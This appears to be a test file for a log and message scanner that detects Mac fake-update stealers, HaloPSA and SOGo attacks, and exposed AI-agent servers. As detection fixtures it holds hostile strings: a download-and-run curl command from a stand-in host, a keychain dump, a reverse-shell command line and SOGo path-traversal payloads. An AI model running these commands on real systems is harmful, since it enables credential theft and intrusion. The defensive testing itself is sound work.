// BlackSwan 1.4.9: Mac fake-update stealers (RPG Stealer), Halo2Shell (HaloPSA), mailcow / SOGo file reads and mailbox fan-in,
// exposed AI-agent servers (UI-TARS MCP, LiteLLM).
import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { analyzeLogs, macFetchRun, haloStep, sogoRead, mcpExposure } from '../www/artex.js';
import { analyzeMsg } from '../www/engine.js';
import { SCAMS } from '../www/scams.js';

const titles = (log) => analyzeLogs(Array.isArray(log) ? log.join('\n') : log).findings.map((f) => `${f.lv}:${f.title}`).join('|');
const req = (ip, sec, method, path, status, ua = 'python-requests/2.28.1') => `${ip} - - [28/Dec/2026:10:00:${String(sec).padStart(2, '0')} +0000] "${method} ${path} HTTP/1.1" ${status} 120 "-" "${ua}"`;

// ---------- Mac fake-update stealers (RPG Stealer) ----------
const PASTED = '2026-12-29T10:00:00Z exec pid=811 /bin/zsh -c curl -fsSk -o /tmp/chrome https://cdn-upd.example.test/c; chmod +x /tmp/chrome; /tmp/chrome >/dev/null 2>&1 & disown';
const DUMP = '2026-12-29T10:02:00Z exec pid=902 security dump-keychain -d /Users/ana/Library/Keychains/login.keychain-db';
test('download-to-temp-and-run commands are caught; ordinary downloads are not', () => {
  assert.equal(macFetchRun(PASTED), '/tmp/chrome');
  assert.equal(macFetchRun('wget -qO /tmp/upd https://x.test/u && /tmp/upd'), '/tmp/upd');
  assert.equal(macFetchRun('curl -L -o $TMPDIR/helper https://x.test/h; chmod 755 $TMPDIR/helper'), '$TMPDIR/helper');
  for (const ok of ['curl -fsSL -o /tmp/node.tar.gz https://nodejs.org/dist/node.tar.gz && tar xzf /tmp/node.tar.gz', '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    'curl -o /tmp/report.csv https://example.test/r.csv; chmod +x /tmp/report.csv.bak', 'curl -o ~/Downloads/app.zip https://example.test/app.zip && open ~/Downloads/app.zip']) assert.equal(macFetchRun(ok), null, ok);
});
test('RPG Stealer traces and a pasted command plus keychain dump are critical', () => {
  const t = titles([PASTED, DUMP]);
  assert.match(t, /4:Terminal command downloaded a program and ran it/); assert.match(t, /4:Keychain or browser password store dumped/);
  assert.match(titles('launchd: Service com.apple.systemservices.launcher started: /Users/ana/Library/Application Support/com.apple.systemservices.launcher/System Services.app'), /4:Mac stealer: RPG Stealer/);
  assert.match(titles('2026-12-29T10:05:00Z exec sh -c "/Users/ana/Library/Application Support/Chrome.Updater/Chrome.Updater.app/Contents/MacOS/Chrome.Updater" --fda-probe'), /4:Mac stealer/);
  assert.match(titles(req('203.0.113.50', 1, 'GET', '/', 200).replace('203.0.113.50', '196.251.107.17')), /4:Known malicious server: 196\.251\.107\.17/);
});
test('real Google updater, ordinary Terminal work and admin keychain listing stay quiet', () => {
  const t = titles(['2026-12-29T10:00:00Z launchd: com.google.Chrome.UpdaterPrivilegedHelper started', '2026-12-29T10:00:01Z exec /Library/Application Support/Google/GoogleUpdater/GoogleUpdater --wake',
    '2026-12-29T10:01:00Z exec security list-keychains -d user', '2026-12-29T10:02:00Z exec curl -fsSL -o /tmp/node.tar.gz https://nodejs.org/x && tar xzf /tmp/node.tar.gz']);
  assert.doesNotMatch(t, /RPG|Terminal command|Keychain/);
});
test('message scanner flags "paste this into Terminal to update Chrome"', () => {
  const r = analyzeMsg('Google Chrome needs a security update. Press Command + Space, open Terminal, then copy the line below into Terminal and press Return.');
  assert.ok(r.rules.includes('clickfix')); assert.ok(r.prob >= 0.75, String(r.prob));
  const ok = analyzeMsg('The Terminal app is in Applications > Utilities. See you at the meetup on Friday!');
  assert.ok(!ok.rules.includes('clickfix')); assert.ok(ok.prob < 0.4);
});

// ---------- Halo2Shell (HaloPSA) ----------
test('Halo2Shell request sequence, user agents, API keys and shells are caught', () => {
  assert.equal(haloStep('POST', '/api/Tickets', 201), 'ticket'); assert.equal(haloStep('POST', '/api/Tickets?includeallwarnings=true', 201), 'warn');
  assert.equal(haloStep('POST', '/api/Tickets?includeallwarnings=true', 400), null); assert.equal(haloStep('GET', '/api/Tickets', 200), null);
  assert.match(titles([req('198.51.100.7', 1, 'POST', '/api/Tickets', 201), req('198.51.100.7', 4, 'POST', '/api/Tickets?includeallwarnings=true', 201)]), /3:HaloPSA exploit pattern/);
  assert.match(titles([req('198.51.100.7', 1, 'POST', '/api/Tickets', 201), req('198.51.100.7', 9, 'POST', '/api/EmailTemplate/preview', 200)]), /4:HaloPSA server attacked/);
  assert.match(titles(req('198.51.100.8', 1, 'GET', '/api/Version', 200, 'Halo2Shell-probe/1.0')), /4:HaloPSA server attacked/);
  assert.match(titles('{"time":"2026-12-28T10:00:00Z","event":"API application created","name":"HALOPSA-OP-7f3a","description":"HALOPSA operator temporary API key"}'), /4:HaloPSA server attacked/);
  const t = titles(['2026-12-28T10:01:00Z Sysmon 1: ParentImage=C:\\Program Files\\Halo\\wkhtmltoimage.exe Image=C:\\Windows\\System32\\cmd.exe CommandLine=cmd.exe /c powershell -f r-1.ps1',
    '2026-12-28T10:01:05Z Sysmon 1: Image=C:\\ProgramData\\h-4f2.exe CommandLine=h-4f2.exe --reverse 203.0.113.99 4444']);
  assert.match(t, /4:HaloPSA server attacked/); assert.match(t, /4:Reverse shell started/);
});
test('normal HaloPSA use does not look like Halo2Shell', () => {
  const t = titles([req('198.51.100.7', 1, 'POST', '/api/Tickets', 201, 'Mozilla/5.0'), req('198.51.100.7', 50, 'POST', '/api/Tickets?includeallwarnings=true', 201, 'Mozilla/5.0'),
    req('198.51.100.9', 2, 'POST', '/api/Tickets?includeallwarnings=true', 201, 'Mozilla/5.0'), req('198.51.100.7', 55, 'GET', '/api/EmailTemplate/3', 200, 'Mozilla/5.0'),
    '2026-12-28T10:01:00Z exec wkhtmltoimage.exe --quality 80 in.html out.png', 'git log --reverse HEAD~5']);
  assert.doesNotMatch(t, /HaloPSA|Reverse shell/);
});

// ---------- mailcow / SOGo ----------
test('SOGo backslash file reads are critical when answered, notes when refused; normal webmail is quiet', () => {
  assert.ok(sogoRead('/SOGo/WebServerResources/..%5c..%5cetc/sogo/sogo.conf')); assert.ok(sogoRead('/y/..\\..\\x')); assert.ok(!sogoRead('/SOGo/WebServerResources/js/Common.js'));
  assert.match(titles(req('198.51.100.20', 1, 'GET', '/SOGo/WebServerResources/..%5c..%5cetc/sogo/sogo.conf', 200, 'curl/8.5.0')), /4:SOGo webmail file read from 198\.51\.100\.20/);
  assert.match(titles(req('198.51.100.21', 1, 'GET', '/SOGo/WebServerResources/..%5Cx', 403, 'curl/8.5.0')), /2:SOGo file-read attempts/);
  assert.doesNotMatch(titles([req('198.51.100.22', 1, 'GET', '/SOGo/WebServerResources/js/Common.js', 200, 'Mozilla/5.0'), req('198.51.100.22', 2, 'GET', '/SOGo/so/ana/Mail/view', 200, 'Mozilla/5.0')]), /SOGo/);
});
const login = (u, ip) => `Dec 28 10:00:01 mail dovecot: imap-login: Login: user=<${u}@example.test>, method=PLAIN, rip=${ip}, lip=10.0.0.5, mpid=123, TLS`;
test('one outside address opening many mailboxes is flagged; webmail container and single users are not', () => {
  assert.match(titles(['ana', 'bo', 'cy', 'di', 'ed', 'fu'].map((u) => login(u, '203.0.113.77'))), /3:One address opened 6 mailboxes: 203\.0\.113\.77/);
  const t = titles([...['ana', 'bo', 'cy', 'di', 'ed', 'fu'].map((u) => login(u, '172.22.1.9')), login('ana', '198.51.100.3'), login('ana', '198.51.100.3'), login('bo', '198.51.100.4')]);
  assert.doesNotMatch(t, /mailboxes/);
});

// ---------- Exposed AI-agent servers ----------
test('UI-TARS MCP servers are judged by how they listen', () => {
  assert.equal(mcpExposure('node /usr/lib/node_modules/@agent-infra/mcp-server-commands/dist/index.js --port 8089'), 'exposed');
  assert.equal(mcpExposure('npx mcp-http-server'), 'exposed');
  assert.equal(mcpExposure('npx @agent-infra/mcp-server-commands --port 8089 --host 127.0.0.1'), 'local');
  assert.equal(mcpExposure('npx @agent-infra/mcp-server-filesystem /home/ana/projects'), 'local');
  assert.equal(mcpExposure('npx @modelcontextprotocol/server-filesystem /home/ana --port 3000'), null);
  assert.match(titles('2026-12-29T09:00:00Z exec node /usr/lib/node_modules/@agent-infra/mcp-server-commands/dist/index.js --port 8089'), /3:AI agent tool server open to the network/);
});
test('LiteLLM management calls from the internet and huge budgets are flagged; internal admin work is not', () => {
  assert.match(titles(req('203.0.113.140', 3, 'POST', '/key/generate', 200)), /3:AI gateway managed from the internet: 203\.0\.113\.140/);
  assert.match(titles('{"time":"2026-12-27T03:00:00Z","path":"/key/generate","key_alias":"svc-sync","max_budget":1000000}'), /4:AI gateway key with a huge budget/);
  const t = titles([req('10.0.0.12', 3, 'POST', '/key/generate', 200), req('203.0.113.140', 4, 'POST', '/key/generate', 401), '{"path":"/key/generate","key_alias":"team-a","max_budget":50}', req('203.0.113.141', 5, 'POST', '/chat/completions', 200)]);
  assert.doesNotMatch(t, /AI gateway/);
});
test('scam library covers this week’s threats', () => {
  const names = SCAMS.map((s) => s[0]).join('|');
  for (const re of [/Chrome update/, /Halo2Shell/, /mailcow/, /UI-TARS/]) assert.match(names, re);
  assert.equal(SCAMS.length, 48);
});

// ---------- Desktop agent mirrors the same rules ----------
const py = ['python3', 'python'].find((p) => { try { execFileSync(p, ['--version'], { stdio: 'ignore' }); return true; } catch { return false; } });
test('desktop agent finds this week’s threats and leaves clean systems alone', { skip: !py && 'no Python here' }, () => {
  const dir = mkdtempSync(join(tmpdir(), 'bsw-'));
  try {
    // Python's ipaddress counts documentation ranges (203.0.113.0/24) as private, so outside addresses here use 81.2.69.0/24.
    const put = (p, s) => { mkdirSync(join(dir, p, '..'), { recursive: true }); writeFileSync(join(dir, p), s); };
    put('bad/Library/LaunchAgents/com.apple.systemservices.launcher.plist', '<plist/>'); put('bad/Library/LaunchAgents/com.apple.photos.sync.plist', '<plist/>');
    put('bad/Library/Application Support/Chrome.Updater/.agent.lock', '');
    put('good/Library/LaunchAgents/com.google.keystone.agent.plist', '<plist/>'); put('good/Library/LaunchAgents/homebrew.mxcl.postgresql.plist', '<plist/>');
    put('bad.log', [PASTED, DUMP, req('198.51.100.7', 1, 'POST', '/api/Tickets', 201), req('198.51.100.7', 9, 'POST', '/api/EmailTemplate/preview', 200),
      'Image=C:\\ProgramData\\h-4f2.exe CommandLine=h-4f2.exe --reverse 203.0.113.99 4444', req('198.51.100.20', 2, 'GET', '/SOGo/WebServerResources/..%5c..%5cetc/sogo/sogo.conf', 200),
      ...['ana', 'bo', 'cy', 'di', 'ed'].map((u) => login(u, '81.2.69.77')), req('81.2.69.140', 3, 'POST', '/key/generate', 200),
      '{"path":"/key/generate","key_alias":"svc","max_budget":1000000}', 'node /x/@agent-infra/mcp-server-commands/dist/index.js --port 8089',
      '{"crossTenantAccessType":"serviceProvider","status":{"errorCode":0}}'].join('\n'));
    put('good.log', [req('198.51.100.7', 1, 'POST', '/api/Tickets', 201, 'Mozilla/5.0'), req('198.51.100.7', 50, 'POST', '/api/Tickets?includeallwarnings=true', 201, 'Mozilla/5.0'),
      '2026-12-29T10:02:00Z exec curl -fsSL -o /tmp/node.tar.gz https://nodejs.org/x && tar xzf /tmp/node.tar.gz', req('198.51.100.22', 1, 'GET', '/SOGo/WebServerResources/js/Common.js', 200),
      login('ana', '198.51.100.3'), req('10.0.0.12', 3, 'POST', '/key/generate', 200), '{"path":"/key/generate","max_budget":50}', 'git log --reverse HEAD~5'].join('\n'));
    const agent = (call) => execFileSync(py, ['-B', '-c', `import sys; sys.path.insert(0, 'www/agent'); import blackswan_agent as a; ${call}`, dir], { encoding: 'utf8' });
    const bad = agent("a.check_mac_persistence(sys.argv[1] + '/bad'); a.check_mcp_servers('node /x/@agent-infra/mcp-server-commands/dist/index.js --port 8089\\nnpx @agent-infra/mcp-server-filesystem /home'); a.check_artex_logs([sys.argv[1] + '/bad.log'])");
    for (const re of [/CRITICAL\] RPG Stealer .*Chrome\.Updater/, /HIGH\].*com\.apple\.photos\.sync\.plist poses as Apple/, /HIGH\] AI agent tool server open to the network: node/, /MEDIUM\] UI-TARS MCP server running/,
      /CRITICAL\] Terminal command downloaded/, /CRITICAL\] Keychain/, /CRITICAL\] HaloPSA server attacked/, /CRITICAL\] Reverse shell/, /CRITICAL\] SOGo webmail file read from 198\.51\.100\.20/,
      /HIGH\] One address opened 5 mailboxes: 81\.2\.69\.77/, /HIGH\] AI gateway managed from the internet/, /CRITICAL\] AI gateway key with a huge budget/, /HIGH\] AI agent tool server open to the network \(UI-TARS MCP\)/]) assert.match(bad, re);
    const good = agent("a.check_mac_persistence(sys.argv[1] + '/good'); a.check_mcp_servers('node server.js --port 3000'); a.check_artex_logs([sys.argv[1] + '/good.log'])");
    assert.doesNotMatch(good, /RPG|poses as Apple|MCP|Terminal command|Keychain|HaloPSA|Reverse|SOGo|mailboxes|AI gateway/);
  } finally { rmSync(dir, { recursive: true, force: true }); }
});
